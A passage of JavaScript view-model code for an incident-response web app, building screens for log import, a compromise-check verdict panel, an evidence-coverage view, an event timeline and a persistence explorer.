      imGoLabel: imOnList.length ? 'Import ' + imOnList.length + ' file' + (imOnList.length === 1 ? '' : 's') : 'Import', imGo: function () { if (!imOnList.length) { return; } if (!s.imWho.trim()) { self.setState({ toast: 'Say who ran the tool: it is kept with the import.' }); return; } self.imImport(imOnList); }, imCancel: function () { self.go('cases'); },
      imPast: IMX.past.map(function (x) { return { when: x[0], what: x[1], detail: x[2], who: x[3] }; }), imNoPast: !IMX.past.length,
      imPrevTitle: imCur ? imCur.name : 'Nothing chosen', imPrevSub: imCur ? imCur.format + (imCur.kind === 'no' ? '' : ' · ' + imCur.zone) : '',
      imPrevHasLevels: !!(imCur && imCur.levels.length), imPrevLevels: imCur ? imCur.levels.map(function (l) { return { label: imFmtN(l[1]) + ' ' + l[0], chip: imLvChip(l[0]) }; }) : [],
      imPrevRows: imCur ? imCur.prev.map(function (r) { return { when: r[0], kind: r[1] + (r[2] ? ' · ' + r[2] : ''), what: r[3], kindStyle: r[2] ? imLvChip(r[2]) : 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: #0858b3; background: #e8f1fc;' }; }) : [],
      imPrevMap: imCur ? imCur.map.map(function (m) { return { col: m[0], to: m[1] }; }) : [],
      cmImport: function () { if (cmK) { self.imOpen(cmM, cmK); } else if (cmM) { self.cmImport(cmM); } },
      imHasCloud: !!IMX.cloud, imTenHead: IMX.tenants && IMX.tenants.length ? 'Tenant for cloud exports: ' + IMX.tenants.join(', ') : 'Which organisation is this case for?',
      imTenText: IMX.tenants && IMX.tenants.length ? '(' + IMX.tenantsFrom + '). Rows for any other organisation are left out and counted, never mixed into this case.' : 'Cloud exports are read only for the case\'s own tenant. Type its domain (for example northwind.example).',
      imTenEditing: !!IMX.cloud && (!!s.imTenEdit || !(IMX.tenants && IMX.tenants.length)), imTenShowChange: !!IMX.cloud && !s.imTenEdit && !!(IMX.tenants && IMX.tenants.length),
      imTenDraft: s.imTenDraft === undefined ? (IMX.tenants || []).join(', ') : s.imTenDraft, imTenSet: function (e) { self.setState({ imTenDraft: e.target.value }); },
      imTenEdit: function () { self.setState({ imTenEdit: true, imTenDraft: (IMX.tenants || []).join(', ') }); },
      imTenApply: function () { if (self.imRescan) { self.imRescan(self.state.imTenDraft || ''); } self.setState({ imTenEdit: false }); },
      imExpRows: IMX.files.filter(function (f) { return f.noTimes && f.kind !== 'no' && !s.imOff[f.id]; }).map(function (f) { var v = (s.imExp || {})[f.id];
        return { name: f.name, zone: IMX.zone || 'case', value: v === undefined ? f.exported : v, set: function (e) { var m = copy(self.state.imExp || {}); m[f.id] = e.target.value; self.setState({ imExp: m }); } }; })
    };
    // ===== compromise check (prototype: CX_SAMPLE; the app supplies the real one through cxModel())
    var CXX = self.cxModel ? self.cxModel() : CX_SAMPLE;
    var CX_V = { confirmed: ['Confirmed', '#ffffff', '#c5221f', 'A record shows it directly.'], likely: ['Likely', '#7a140c', '#fbd3cf', 'Several records point to it; none shows it directly.'], possible: ['Possible', '#5c3b00', '#fff0d1', 'One sign, or signs that have an innocent explanation.'], clear: ['Clear', '#1c6b31', '#e3f6e8', 'Looked, the sources cover the window, and nothing was found.'], unknown: ['Can\u2019t tell', '#3c3c43', '#e5e5ea', 'The records needed are missing or were switched off.'], loading: ['Working', '#3c3c43', '#e5e5ea', ''] };
    var cxChip = function (v, big) { var c = CX_V[v] || CX_V.unknown; return 'flex: none; font-size: ' + (big ? '13' : '11') + 'px; font-weight: 700; letter-spacing: 0.02em; padding: ' + (big ? '4px 12px' : '2px 9px') + '; border-radius: 999px; color: ' + c[1] + '; background: ' + c[2] + ';'; };
    var cxAll = []; CXX.parts.forEach(function (q) { q.ev.forEach(function (e) { cxAll.push(e[0]); }); });
    var cxTechSel = /^tech:/.test(s.cxSel) ? s.cxSel.slice(5) : '';
    var cxR = cxTechSel ? null : (CXX.recs[s.cxSel] || CXX.recs[cxAll[0]]);
    var cxHeroBad = CXX.overall === 'confirmed' || CXX.overall === 'likely';
    var cxVals = {
      isCompromise: s.screen === 'compromise', cxCaseName: CXX.caseName, cxScope: CXX.scope, cxBack: function () { self.go('cases'); }, cxGoCoverage: function () { self.cxJump(CXX.m365 ? 'm365' : 'coverage'); },
      cxRecheck: function () { self.cxRecheck(); }, cxMakeFindings: function () { self.cxMakeFindings(); },
      cxHero: { label: (CX_V[CXX.overall] || CX_V.unknown)[0].toUpperCase(), chip: cxChip(CXX.overall, true), text: CXX.headline, basis: CXX.basis, gaps: CXX.gaps,
        style: 'flex: none; display: flex; flex-direction: column; gap: 8px; padding: 18px 20px; border-radius: 16px; ' + (cxHeroBad ? 'background: #fdecea; color: #7a140c;' : CXX.overall === 'clear' ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #fff4e5; color: #5c3b00;') },
      cxParts: CXX.parts.map(function (q, i) {
        return { n: String(i + 1), q: q.q, label: (CX_V[q.v] || CX_V.unknown)[0], chip: cxChip(q.v), answer: q.answer, hasLimit: !!q.limit, limit: q.limit, zoneHead: CXX.zoneHead,
          numStyle: 'flex: none; width: 28px; height: 28px; border-radius: 50%; display: grid; place-items: center; font-size: 14px; font-weight: 700; color: #ffffff; background: ' + (q.v === 'clear' ? '#34a853' : q.v === 'unknown' ? '#8e8e93' : q.v === 'possible' ? '#f0a020' : '#c5221f') + ';',
          tech: q.tech.map(function (x) { var on = cxTechSel === x[0]; return { id: x[0], name: x[1], pick: function () { self.setState({ cxSel: 'tech:' + x[0] }); }, style: 'border: 1px solid ' + (on ? '#0a6cdb' : '#d1d1d6') + '; background: ' + (on ? '#e8f1fc' : '#ffffff') + '; color: #1c1c1e; border-radius: 8px; padding: 3px 8px; font-size: 12px; font-family: ui-monospace, Consolas, monospace;' }; }),
          ev: q.ev.map(function (e) { var on = s.cxSel === e[0];
            return { when: e[1], what: e[2], detail: e[3], src: e[4], pick: function () { self.setState({ cxSel: e[0] }); },
              style: 'width: 100%; display: grid; grid-template-columns: 132px minmax(0, 1fr) 150px; gap: 12px; align-items: baseline; padding: 9px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }) }; }),
      cxTodoNote: 'Ticks are kept in the case with who and when',
      cxTodo: CXX.todo.map(function (x, i) { var d = s.cxDone[x[0]];
        return { title: (i + 1) + '. ' + x[1], why: x[2], done: d ? 'Done · ' + d : '', tick: d ? '\u2713' : '', aria: (d ? 'Mark not done: ' : 'Mark done: ') + x[1], titleStyle: 'font-size: 14px; line-height: 19px; font-weight: 600;' + (d ? ' color: #636366;' : ''),
          box: 'width: 22px; height: 22px; margin-top: 1px; border-radius: 6px; border: 2px solid ' + (d ? '#34a853' : '#c6c6c8') + '; background: ' + (d ? '#34a853' : '#ffffff') + '; color: #ffffff; font-size: 13px; font-weight: 700; padding: 0; display: grid; place-items: center;',
          toggle: function () { self.cxToggle(x[0], x[1], !d); } }; }),
      cxLegend: ['confirmed', 'likely', 'possible', 'clear', 'unknown'].map(function (k) { return { label: CX_V[k][0], chip: cxChip(k), text: CX_V[k][3] }; }),
      cxDetKind: cxTechSel ? 'MITRE ATT&CK TECHNIQUE' : 'EVIDENCE', cxDetTitle: cxTechSel ? cxTechSel + ' ' + ((CXX.parts.map(function (q) { return q.tech.filter(function (x) { return x[0] === cxTechSel; })[0]; }).filter(Boolean)[0] || ['', ''])[1]) : (cxR ? cxR[0] : ''), cxDetWhyLabel: cxTechSel ? 'What it means: ' : 'Why it counts: ',
      cxDetHasWhy: !!(cxTechSel || cxR), cxDetWhy: cxTechSel ? (CXX.techs[cxTechSel] || '') : (cxR ? cxR[1] : ''),
      cxDetRows: cxTechSel ? CXX.parts.filter(function (q) { return q.tech.some(function (x) { return x[0] === cxTechSel; }); }).map(function (q) { return { k: 'Used in', v: q.q, style: '' }; })
        : (cxR ? cxR[2].map(function (r) { return { k: r[0], v: r[1], style: /Records|File|HostUrl|SHA|Program|Runs|Where|Acquisition|Instance/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : []),
      cxDetHasFalse: !cxTechSel && !!cxR, cxDetFalse: cxR ? cxR[3] : '',
      cxDetOpenLabel: cxTechSel ? 'Show its evidence' : (cxR && cxR[4] === 'persist' ? 'Open in Startup items' : cxR && cxR[4] === 'remote' ? 'Open in Remote access' : cxR && cxR[4] === 'm365' ? 'Open Microsoft 365' : 'Open in Timeline'),
      cxDetOpen: function () { if (cxTechSel) { var q = CXX.parts.filter(function (q) { return q.tech.some(function (x) { return x[0] === cxTechSel; }); })[0]; if (q && q.ev.length) { self.setState({ cxSel: q.ev[0][0] }); } return; } self.cxJump(cxR ? cxR[4] : 'timeline'); },
      cmCompromise: function () { self.cxOpen(cmM, cmK); }
    };
    // ===== what the evidence covers (prototype: CV_SAMPLE; the app supplies the real one through cvModel())
    var CVX = self.cvModel ? self.cvModel() : CV_SAMPLE;
    var cvMs = function (d) { return d ? Date.UTC(+d.slice(0, 4), +d.slice(5, 7) - 1, +d.slice(8, 10)) : 0; };
    var cvA = cvMs(CVX.axis[0]), cvZ = cvMs(CVX.axis[1]) || (cvA + 864e5), cvPct = function (d) { return Math.max(0, Math.min(100, 100 * (cvMs(d) - cvA) / ((cvZ - cvA) || 1))); };
    var cvSt = { ok: ['Covers the window', '#1c6b31', '#e3f6e8', '#34a853'], gap: ['Gap', '#a11b12', '#fdecea', '#e8a29b'], off: ['Off', '#5c3b00', '#fff4e5', '#f0c27a'], none: ['Not there', '#3c3c43', '#e5e5ea', '#c7c7cc'], review: ['Check', '#5c3b00', '#fff4e5', ''], blocked: ['Blocked', '#a11b12', '#fdecea', ''] };
    var cvChip = function (k) { var c = cvSt[k] || cvSt.none; return 'justify-self: start; align-self: center; font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + c[1] + '; background: ' + c[2] + ';'; };
    var cvItems = [].concat(CVX.sources.map(function (x) { return ['src:' + x.id, 'SOURCE', x.name, x.rows, x.advice]; }), CVX.settings.map(function (x) { return ['set:' + x.id, 'LOGGING SETTING', x.name, [['State at collection', x.state], ['What it means', x.meaning]].concat(x.rows || []), x.advice]; }), CVX.av.map(function (x) { return ['av:' + x.id, 'SECURITY SOFTWARE', x.tool, [['Product', x.product], ['Result', x.result], ['When', x.when]].concat(x.rows || []), '']; }));
    var cvCur = cvItems.filter(function (x) { return x[0] === s.cvSel; })[0] || cvItems[0];
    var cvGaps = CVX.sources.filter(function (x) { return x.status === 'gap'; }).length, cvOff = CVX.sources.filter(function (x) { return x.status === 'off'; }).length + CVX.settings.filter(function (x) { return x.bad !== undefined ? x.bad : /^Off$/.test(x.state); }).length, cvBlk = CVX.av.filter(function (x) { return x.state === 'blocked'; }).length;
    var cvRow = function (on) { return 'width: 100%; display: grid; gap: 12px; align-items: center; padding: 8px 6px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; border-radius: 8px; ' + (on ? 'background: #e8f1fc;' : 'background: transparent;'); };
    var cvVals = {
      isCoverage: s.screen === 'coverage', cvCaseName: CVX.caseName, cvScope: CVX.scope, cvBack: function () { self.go('cases'); },
      cvBanner: CVX.noRun ? { text: CVX.scope, icon: 'M12 8v4M12 16v.01M12 3a9 9 0 1 0 0 18 9 9 0 0 0 0-18z', style: 'flex: none; display: flex; gap: 10px; padding: 12px 16px; border-radius: 14px; background: #e5e5ea; color: #3c3c43; font-size: 14px;' } : (cvGaps || cvOff || cvBlk) ? { text: [cvGaps ? cvGaps + ' source' + (cvGaps === 1 ? ' does' : 's do') + ' not reach back to the start of the incident window' : '', cvOff ? cvOff + ' kind' + (cvOff === 1 ? '' : 's') + ' of logging ' + (cvOff === 1 ? 'was' : 'were') + ' off' : '', cvBlk ? cvBlk + ' traceCORE part' + (cvBlk === 1 ? '' : 's') + ' blocked by antivirus' : ''].filter(function (t) { return t; }).join('; ') + '. Absence of a record in these areas is not evidence that nothing happened.', icon: 'M12 9v4M12 17v.01M10.3 3.9L1.8 18a2 2 0 0 0 1.7 3h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0z', style: 'flex: none; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; background: #fff4e5; color: #5c3b00; font-size: 14px; line-height: 20px;' }
        : { text: 'Every source reaches back past the start of the incident window and the key logging was on.', icon: 'M5 12l4 4 10-10', style: 'flex: none; display: flex; gap: 10px; padding: 12px 16px; border-radius: 14px; background: #e3f6e8; color: #1c6b31; font-size: 14px;' },
      cvAxisNote: 'Shaded: the incident window. Bars: from the oldest to the newest record each source still held.',
      cvTicks: CVX.ticks.map(function (t) { return { t: t }; }),
      cvWinStyle: CVX.window[0] ? 'position: absolute; top: 0; bottom: 0; left: ' + cvPct(CVX.window[0]) + '%; width: ' + (cvPct(CVX.window[1]) - cvPct(CVX.window[0])) + '%; background: rgba(10, 108, 219, 0.14); border-left: 2px solid #0a6cdb; border-right: 2px solid #0a6cdb;' : 'display: none;',
      cvSources: CVX.sources.map(function (x) { var c = cvSt[x.status] || cvSt.none; var on = s.cvSel === 'src:' + x.id;
        return { name: x.name, sub: x.sub, status: x.text, chip: cvChip(x.status), pick: function () { self.setState({ cvSel: 'src:' + x.id }); }, style: cvRow(on) + ' grid-template-columns: 190px minmax(0, 1fr) 150px;',
          bar: x.from ? 'position: absolute; top: 5px; height: 12px; border-radius: 4px; left: ' + cvPct(x.from) + '%; width: ' + Math.max(1, cvPct(x.to) - cvPct(x.from)) + '%; background: ' + c[3] + ';' : 'display: none;' }; }),
      cvSettings: CVX.settings.map(function (x) { var on = s.cvSel === 'set:' + x.id; var bad = x.bad !== undefined ? x.bad : /^(Off|\d+ MB|\d+ min)/.test(x.state);
        return { name: x.name, meaning: x.meaning, state: x.state, chip: cvChip(bad ? 'off' : 'ok'), dot: 'width: 8px; height: 8px; border-radius: 50%; background: ' + (bad ? '#f0a020' : '#34a853') + ';', pick: function () { self.setState({ cvSel: 'set:' + x.id }); }, style: cvRow(on) + ' grid-template-columns: 8px minmax(0, 1fr) 110px;' }; }),
      cvAvNote: CVX.avNote,
      cvAv: CVX.av.map(function (x) { var on = s.cvSel === 'av:' + x.id; return { product: x.product, tool: x.tool, result: x.result, when: x.when, chip: cvChip(x.state), pick: function () { self.setState({ cvSel: 'av:' + x.id }); }, style: cvRow(on) + ' grid-template-columns: minmax(0, 1fr) minmax(0, 1fr) 130px 150px;' }; }),
      cvDetKind: cvCur ? cvCur[1] : '', cvDetTitle: cvCur ? cvCur[2] : '', cvHasAdvice: !!(cvCur && cvCur[4]), cvAdvice: cvCur ? (cvCur[4] || '') : '',
      cvDetRows: cvCur ? cvCur[3].map(function (r) { return { k: r[0], v: r[1], style: /Source|File|Custody/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : [],
      cmCoverage: function () { self.cvOpen(cmM, cmK); }, cmExposure: function () { self.xpOpen(cmM, cmK); }
    };
    // ===== unified timeline (prototype: TL_SAMPLE; the app supplies the real one through tlModel())
    var TLX = self.tlModel ? self.tlModel() : TL_SAMPLE;
    var tlTog = function (key, v) { var a = (s[key] || []).slice(); var i = a.indexOf(v); if (i >= 0) { a.splice(i, 1); } else { a.push(v); } var o = { tlPage: 1 }; o[key] = a; self.tlFilter(o); };
    var tlPins = TLX.pins || s.tlPins, tlNotes = TLX.notes || s.tlNotes, tlTagsOf = TLX.tagsOf || s.tlTagMap || {};
    var tlRowsAll = TLX.rows.slice().sort(function (a, b) { return a.utc < b.utc ? -1 : 1; });
    var tlShown = TLX.serverFiltered ? TLX.rows : tlRowsAll.filter(function (r) { return (!s.tlKinds.length || s.tlKinds.indexOf(r.kind) >= 0) && (!s.tlAccts.length || s.tlAccts.indexOf(r.acct) >= 0) && (!s.tlSrcs.length || s.tlSrcs.indexOf(r.src) >= 0) && (!s.tlText || (r.act + ' ' + r.acct + ' ' + r.src).toLowerCase().indexOf(s.tlText.toLowerCase()) >= 0); });
    var tlCount = function (field) { var m = {}; tlRowsAll.forEach(function (r) { var k = r[field]; if (k) { m[k] = (m[k] || 0) + 1; } }); return Object.keys(m).sort(function (a, b) { return m[b] - m[a]; }).map(function (k) { return [k, m[k]]; }); };
    var tlFacet = function (field, key) { return ((TLX.facets && TLX.facets[field]) || tlCount(field)).map(function (f) { var on = (s[key] || []).indexOf(f[0]) >= 0; return { label: f[0], count: f[1], tick: on ? '✓' : '', pick: function () { tlTog(key, f[0]); }, box: 'width: 16px; height: 16px; flex: none; border-radius: 4px; display: inline-flex; align-items: center; justify-content: center; font-size: 11px; ' + (on ? 'background: #0a6cdb; color: #ffffff;' : 'border: 1px solid #c6c6c8;'), style: 'display: flex; align-items: center; gap: 8px; min-height: 30px; padding: 0 4px; border: 0; border-radius: 8px; background: transparent; text-align: left; font-size: 13px;' }; }); };
    var tlCur = TLX.rows.filter(function (r) { return r.id === s.tlSel; })[0] || tlShown[0] || null;
    var tlFmt = function (t) { var d = new Date(Date.parse(t.replace(' ', 'T') + ':00')); var h = d.getHours(); return d.getDate() + ' ' + ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][d.getMonth()] + ', ' + (h % 12 || 12) + ':' + String(d.getMinutes()).padStart(2, '0') + ' ' + (h < 12 ? 'AM' : 'PM'); };
    var tlMax = Math.max.apply(null, (TLX.bars ? TLX.bars.map(function (b) { return b.n; }) : TLX.hours).concat([1]));
    var tlVals = {
      isTimeline: s.screen === 'timeline', tlCaseName: TLX.caseName, tlScope: TLX.scope, tlBack: function () { self.go('cases'); }, tlText: s.tlText,
      tlOnText: function (e) { self.tlFilter({ tlText: e.target.value, tlPage: 1 }); }, tlClear: function () { self.tlFilter({ tlKinds: [], tlAccts: [], tlSrcs: [], tlText: '', tlPage: 1 }); },
      tlKinds: tlFacet('kind', 'tlKinds'), tlAccounts: tlFacet('acct', 'tlAccts').slice(0, 6), tlSources: tlFacet('src', 'tlSrcs'),
      tlTitle: TLX.title || (s.tlKinds.length || s.tlAccts.length || s.tlSrcs.length || s.tlText ? tlShown.length + ' of ' + TLX.total.toLocaleString() + ' records' : TLX.total.toLocaleString() + ' records'),
      tlRanges: [['window', 'Incident window'], ['day', 'One day'], ['all', 'Everything']].map(function (r) { var on = s.tlRange === r[0]; return { label: r[1], pick: function () { self.tlFilter({ tlRange: r[0], tlPage: 1 }); }, style: 'min-height: 30px; padding: 0 11px; border-radius: 999px; font-size: 12px; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; }),
      tlExport: function () { self.tlExport(); },
      tlWinBand: 'position: absolute; left: ' + (TLX.band ? TLX.band[0] : 0) + '%; width: ' + (TLX.band ? TLX.band[1] : 100) + '%; top: 0; bottom: 0;' + (TLX.band && !TLX.band[1] ? ' display: none;' : '') + ' background: rgba(10, 108, 219, 0.06); border-left: 2px solid #0a6cdb; border-right: 2px solid #0a6cdb; border-radius: 4px; pointer-events: none;',
      tlBars: (TLX.bars || TLX.hours.map(function (n, i) { var day = i < 24 ? '2 Nov' : '3 Nov'; var h = i % 24; return { n: n, tip: day + ' ' + (h % 12 || 12) + ' ' + (h < 12 ? 'AM' : 'PM') + ': ' + n + ' records', key: '' }; })).map(function (b) { return { tip: b.tip, pick: function () { self.tlZoom(b); }, style: 'position: relative; flex: 1; min-width: 2px; height: ' + Math.max(2, Math.round(66 * b.n / tlMax)) + 'px; border: 0; padding: 0; border-radius: 2px 2px 0 0; background: ' + (b.n ? '#0a6cdb' : '#e5e5ea') + ';' }; }),
      tlTicks: (TLX.ticks || ['2 Nov 12 AM', '2 Nov 12 PM', '3 Nov 12 AM', '3 Nov 12 PM', '4 Nov 12 AM']).map(function (t) { return { t: t }; }),
      tlHistNote: TLX.histNote || ('Records per hour, ' + TLX.zone + ' time. The blue band is the incident window from the matter. Click a bar to zoom in.'),
      tlZoneHead: 'Time (' + TLX.zone + ')',
      tlRows: tlShown.map(function (r) { var on = tlCur && r.id === tlCur.id; var col = TL_KIND_COL[r.kind] || ['#3c3c43', '#e5e5ea'];
        return { time: tlFmt(r.t).replace(', ', ' · '), flag: r.flag, flagStyle: r.flag ? 'font-size: 11px; font-weight: 700; color: #5c3b00;' : 'display: none;', kind: r.kind, account: r.acct, action: r.act, source: r.src, pin: tlPins[r.id] ? '📌 ' : '',
          chip: 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + col[0] + '; background: ' + col[1] + ';', pick: function () { self.setState({ tlSel: r.id }); },
          style: 'width: 100%; display: grid; grid-template-columns: 104px 128px minmax(0, 1fr) 96px; gap: 12px; align-items: start; padding: 10px 14px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }),
      tlPageText: TLX.pageText || ('Showing 1–' + tlShown.length + ' of ' + (s.tlKinds.length || s.tlAccts.length || s.tlSrcs.length || s.tlText ? tlShown.length : TLX.total.toLocaleString()) + ' · 200 per page · oldest first'),
      tlPrev: function () { self.tlPageBy(-1); }, tlNext: function () { self.tlPageBy(1); },
      tlHasCur: !!tlCur, tlCurKind: tlCur ? tlCur.kind : '', tlCurAction: tlCur ? tlCur.act : '', tlCurChip: tlCur ? 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + (TL_KIND_COL[tlCur.kind] || ['#3c3c43', '#e5e5ea'])[0] + '; background: ' + (TL_KIND_COL[tlCur.kind] || ['#3c3c43', '#e5e5ea'])[1] + ';' : '',
      tlHasWarn: !!(tlCur && tlCur.warn), tlCurWarn: tlCur ? (tlCur.warn || '') : '',
      tlCurRows: tlCur ? [['When (' + TLX.zone + ')', tlCur.t + ':00'], ['UTC', tlCur.utc]].concat(tlCur.acct ? [['Account', tlCur.acct]] : []).concat(tlCur.rows).concat([['Computer', tlCur.computer || 'WORKSTATION-01'], ['Record ID', tlCur.recId || ('laptop-' + tlCur.id + '-3f9c2a1e7b')]]).map(function (x) { return { k: x[0], v: x[1], style: /Source|path|SHA|Record ID/.test(x[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : [],
      tlPinLabel: tlCur && tlPins[tlCur.id] ? 'Unpin' : 'Pin to case', tlPinCur: function () { if (tlCur) { self.tlSetPin(tlCur.id, !tlPins[tlCur.id]); } },
      tlTagChips: (TLX.tags || ['Key event', 'Attacker', 'User', 'Our IT', 'Follow up']).map(function (t) { var cur = tlCur ? (tlTagsOf[tlCur.id] || []) : []; var on = cur.indexOf(t) >= 0; return { label: (on ? '✓ ' : '') + t, pick: function () { if (!tlCur) { return; } var a = cur.slice(); var i = a.indexOf(t); if (i >= 0) { a.splice(i, 1); } else { a.push(t); } self.tlSetTags(tlCur.id, a); }, style: 'min-height: 28px; padding: 0 10px; border-radius: 999px; font-size: 12px; ' + (on ? 'border: 0; background: #123047; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff; color: #3c3c43;') }; }),
      tlFindingCur: function () { if (tlCur) { self.tlMakeFinding(tlCur); } },
      tlCurNote: tlCur ? (tlNotes[tlCur.id] || '') : '', tlOnNote: function (e) { if (tlCur) { self.tlTypeNote(tlCur.id, e.target.value); } }, tlNoteBlur: function (e) { if (tlCur) { self.tlSaveNote(tlCur.id, e.target.value); } },
      cmTimeline: function () { self.tlOpen(cmM, cmK); }
    };
    // ===== persistence explorer (prototype: PE_SAMPLE; the app supplies the real one through peModel())
    var PEX = self.peModel ? self.peModel() : PE_SAMPLE;
    var peRank = { review: 0, notyours: 1, unknown: 2, known: 3, yours: 4, microsoft: 5 };
    var peIsReview = function (it) { return it.status === 'review' || it.status === 'notyours' || it.status === 'unknown'; };
    var peInWin = function (it) { var t = Date.parse(it.when + ':00'); return t >= Date.parse(PEX.window[0] + ':00') && t <= Date.parse(PEX.window[1] + ':00'); };
    var peAll = PEX.items.slice().sort(function (a, b) { return (peRank[a.status] - peRank[b.status]) || (a.when < b.when ? 1 : -1); });
    var peInCat = peAll.filter(function (it) { return s.peCat === 'review' ? peIsReview(it) : s.peCat === 'all' ? true : it.cat === s.peCat; })
      .filter(function (it) { return s.peFilter === 'all' || (s.peFilter === 'window' ? peInWin(it) : s.peFilter === 'hide-ms' ? it.status !== 'microsoft' : true); });
    var peCur = peAll.filter(function (it) { return it.id === s.peSel; })[0] || peInCat[0] || null;
    var peChipF = function (st) { var c = PE_STATUS[st] || PE_STATUS.unknown; return 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + c[1] + '; background: ' + c[2] + ';'; };
    var peFmt = function (iso) { if (!iso) { return 'Not known'; } var d = new Date(Date.parse(iso + ':00')); var h = d.getHours(); return d.getDate() + ' ' + ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][d.getMonth()] + ' ' + d.getFullYear() + ', ' + (h % 12 || 12) + ':' + String(d.getMinutes()).padStart(2, '0') + ' ' + (h < 12 ? 'AM' : 'PM'); };
    var peRev = peAll.filter(peIsReview);
    var peRecId = s.peRec || (peCur ? peCur.rec : '');
    var peR = PE_RECS[peRecId] || (PEX.recs ? PEX.recs[peRecId] : null);
    var peVals = {
      isPersist: s.screen === 'persist', peCaseName: PEX.caseName, peScope: PEX.scope, peProfiles: PEX.profiles, peBack: function () { self.go('cases'); },
      peCats: [['review', 'Needs review'], ['all', 'Everything']].concat(PE_CATS).map(function (c) { var on = s.peCat === c[0]; var list = c[0] === 'review' ? peRev : c[0] === 'all' ? peAll : peAll.filter(function (it) { return it.cat === c[0]; }); var bad = list.filter(peIsReview).length;
        return { label: c[1], count: list.length || (PEX.checked && PEX.checked[c[0]] ? '0' : list.length), badge: bad && c[0] !== 'review' ? String(bad) : '', badgeStyle: bad && c[0] !== 'review' ? 'font-size: 11px; font-weight: 700; padding: 1px 7px; border-radius: 999px; background: #fdecea; color: #a11b12;' : 'display: none;',
          pick: function () { self.setState({ peCat: c[0], peSel: '', peRec: '' }); }, style: 'width: 100%; display: flex; align-items: center; gap: 8px; min-height: 40px; padding: 0 16px; border: 0; text-align: left; font-size: 14px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb; font-weight: 600;' : 'background: #ffffff;') + (c[0] === 'all' ? ' border-bottom: 1px solid #e5e5ea;' : '') }; }),
      peBanner: PEX.noRun ? { text: PEX.scope, icon: 'M12 8v4M12 16v.01M12 3a9 9 0 1 0 0 18 9 9 0 0 0 0-18z', style: 'flex: none; display: flex; gap: 10px; padding: 12px 16px; border-radius: 14px; background: #e5e5ea; color: #3c3c43; font-size: 14px;' } : peRev.length ? { text: peRev.length + ' item' + (peRev.length === 1 ? '' : 's') + ' set to start automatically need review' + (peRev.filter(peInWin).length ? ', ' + peRev.filter(peInWin).length + ' first seen during the incident window.' : '.') + ' Everything else is signed by Microsoft, a known vendor, or your IT.', icon: 'M12 9v4M12 17v.01M10.3 3.9L1.8 18a2 2 0 0 0 1.7 3h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0z', style: 'flex: none; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border-radius: 14px; background: #fdecea; color: #7a140c; font-size: 14px; line-height: 20px;' }
        : { text: 'Nothing that starts automatically needs review.', icon: 'M5 12l4 4 10-10', style: 'flex: none; display: flex; gap: 10px; padding: 12px 16px; border-radius: 14px; background: #e3f6e8; color: #1c6b31; font-size: 14px;' },
      peCatTitle: (([['review', 'Needs review'], ['all', 'Everything']].concat(PE_CATS)).filter(function (c) { return c[0] === s.peCat; })[0] || ['', ''])[1],
      peFilters: [['all', 'All'], ['window', 'First seen in the window'], ['hide-ms', 'Hide Microsoft']].map(function (f) { var on = s.peFilter === f[0]; return { label: f[1], pick: function () { self.setState({ peFilter: f[0] }); }, style: 'min-height: 30px; padding: 0 11px; border-radius: 999px; font-size: 12px; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; }),
      peItems: peInCat.map(function (it) { var on = peCur && it.id === peCur.id; var w = peInWin(it);
        return { name: it.name, cat: ((PE_CATS.filter(function (c) { return c[0] === it.cat; })[0]) || ['', ''])[1], cmd: it.cmd, status: (PE_STATUS[it.status] || PE_STATUS.unknown)[0] + (it.status === 'yours' && it.profile ? ' · ' + it.profile.split(' – ')[0] : ''), chip: peChipF(it.status) + ' align-self: flex-start; justify-self: start;',
          when: peFmt(it.when) + (w ? ' · in window' : ''), whenColor: w ? '#a11b12' : '#636366', pick: function () { self.setState({ peSel: it.id, peRec: '' }); },
          style: 'width: 100%; display: grid; grid-template-columns: minmax(0, 1fr) minmax(0, 1.4fr) 128px 112px; gap: 12px; align-items: start; padding: 11px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') + (it.status === 'microsoft' ? ' color: #636366;' : '') }; }),
      peNone: !peInCat.length, peNoneText: PEX.noRun ? PEX.scope : (PEX.checked && PEX.checked[s.peCat] ? PEX.checked[s.peCat] + (/^(Could not|Not collected|Not checked)/.test(PEX.checked[s.peCat]) ? '.' : '. Checked in the preserved copies.') : 'Nothing here.'),
